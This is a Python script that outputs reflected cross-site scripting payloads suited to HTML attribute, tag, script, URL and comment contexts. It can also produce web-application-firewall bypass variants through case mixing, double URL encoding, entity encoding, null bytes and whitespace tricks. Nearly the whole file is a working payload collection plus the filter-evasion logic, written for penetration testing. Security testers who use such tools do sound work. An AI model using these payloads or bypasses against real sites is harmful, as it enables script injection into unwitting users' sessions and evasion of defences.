#!/usr/bin/env python3
"""
Context-Aware XSS Payload Generator

Description:
    Takes a reflected string and its HTML context (attribute, tag, script,
    URL, comment) and generates appropriate XSS payloads with proper
    encoding and escaping for that context. Includes filter bypass variants.

Usage:
    python context-aware-xss.py --context attribute --tag input --attr value
    python context-aware-xss.py --context script --quote single
    python context-aware-xss.py --context tag --tag div

Related KB Article:
    webapp-kb/07-injection/xss-reflected.md
"""

import argparse
import html
import urllib.parse
import sys

# Payloads by injection context
CONTEXT_PAYLOADS = {
    "attribute": {
        "double_quote": [
            '"><script>alert(1)</script>',
            '" onfocus="alert(1)" autofocus="',
            '" onmouseover="alert(1)" style="position:fixed;top:0;left:0;width:100%;height:100%"',
            '" onfocusin="alert(1)" contenteditable tabindex="1"',
            '"><img src=x onerror=alert(1)>',
            '"><svg/onload=alert(1)>',
            '" accesskey="x" onclick="alert(1)" ',
        ],
        "single_quote": [
            "'><script>alert(1)</script>",
            "' onfocus='alert(1)' autofocus='",
            "' onmouseover='alert(1)' style='position:fixed;top:0;left:0;width:100%;height:100%'",
            "'><img src=x onerror=alert(1)>",
            "'><svg/onload=alert(1)>",
        ],
        "no_quote": [
            " onfocus=alert(1) autofocus ",
            " onmouseover=alert(1) ",
            "><img src=x onerror=alert(1)>",
            "><svg/onload=alert(1)>",
        ],
    },
    "tag": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<math><mtext><table><mglyph><svg><mtext><textarea><path id=x "
        "xmlns=http://www.w3.org/2000/svg><set attributeName=d to='alert(1)'/>",
        "<iframe srcdoc='<script>alert(1)</script>'>",
    ],
    "script": {
        "single_quote": [
            "';alert(1)//",
            "';alert(1);'",
            "'-alert(1)-'",
            "'+(alert(1))+'",
            "\\';alert(1)//",
        ],
        "double_quote": [
            '";alert(1)//',
            '";alert(1);"',
            '"-alert(1)-"',
            '"+(alert(1))+"',
        ],
        "template_literal": [
            "${alert(1)}",
            "`+alert(1)+`",
        ],
        "no_quote": [
            ";alert(1)//",
            "-alert(1)-",
            "</script><script>alert(1)</script>",
        ],
    },
    "url": [
        "javascript:alert(1)",
        "javascript:alert(1)//",
        "data:text/html,<script>alert(1)</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        "javascript:/*--></title></style></textarea></script><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    ],
    "comment": [
        "--><script>alert(1)</script><!--",
        "--><img src=x onerror=alert(1)><!--",
        "--%3E%3Cscript%3Ealert(1)%3C/script%3E%3C!--",
    ],
}

# WAF bypass encoding variants
BYPASS_ENCODINGS = {
    "case_mix": lambda p: p.replace("script", "ScRiPt").replace("alert", "aLeRt"),
    "double_url": lambda p: urllib.parse.quote(urllib.parse.quote(p)),
    "html_entities": lambda p: "".join("&#x%02x;" % ord(c) if c in "<>\"'" else c for c in p),
    "null_byte": lambda p: p.replace("<", "%00<").replace(">", "%00>"),
    "tab_newline": lambda p: p.replace("(", "%09(").replace(")", "%0a)"),
}


def generate_payloads(context, quote="double_quote", include_bypasses=False):
    """Generate XSS payloads for the specified context.

    Args:
        context: HTML context type
        quote: Quote style for attribute/script contexts
        include_bypasses: Whether to include WAF bypass variants

    Returns:
        List of payload strings
    """
    payloads = []

    if context == "attribute":
        base_payloads = CONTEXT_PAYLOADS["attribute"].get(quote, [])
        payloads.extend(base_payloads)
    elif context == "script":
        base_payloads = CONTEXT_PAYLOADS["script"].get(quote, [])
        payloads.extend(base_payloads)
    elif context in ("tag", "url", "comment"):
        payloads.extend(CONTEXT_PAYLOADS[context])
    else:
        print("[!] Unknown context: %s" % context, file=sys.stderr)
        return []

    if include_bypasses:
        bypass_payloads = []
        for payload in payloads:
            for name, encoder in BYPASS_ENCODINGS.items():
                try:
                    encoded = encoder(payload)
                    if encoded != payload:
                        bypass_payloads.append("  [%s] %s" % (name, encoded))
                except Exception:
                    pass
        payloads.extend(bypass_payloads)

    return payloads


def main():
    parser = argparse.ArgumentParser(
        description="Context-Aware XSS Payload Generator"
    )
    parser.add_argument("--context", required=True,
                        choices=["attribute", "tag", "script", "url", "comment"],
                        help="HTML injection context")
    parser.add_argument("--quote", default="double_quote",
                        choices=["single_quote", "double_quote", "no_quote",
                                 "template_literal"],
                        help="Quote style (for attribute/script contexts)")
    parser.add_argument("--bypasses", action="store_true",
                        help="Include WAF bypass encoding variants")
    parser.add_argument("-o", "--output", default=None,
                        help="Output file (default: stdout)")

    args = parser.parse_args()

    print("[*] Context: %s | Quote: %s | Bypasses: %s" % (
        args.context, args.quote, "ON" if args.bypasses else "OFF"
    ), file=sys.stderr)

    payloads = generate_payloads(args.context, args.quote, args.bypasses)

    output = open(args.output, "w") if args.output else sys.stdout
    try:
        for i, payload in enumerate(payloads, 1):
            output.write("%s\n" % payload)
    finally:
        if args.output:
            output.close()

    print("[+] Generated %d payloads" % len(payloads), file=sys.stderr)


if __name__ == "__main__":
    main()
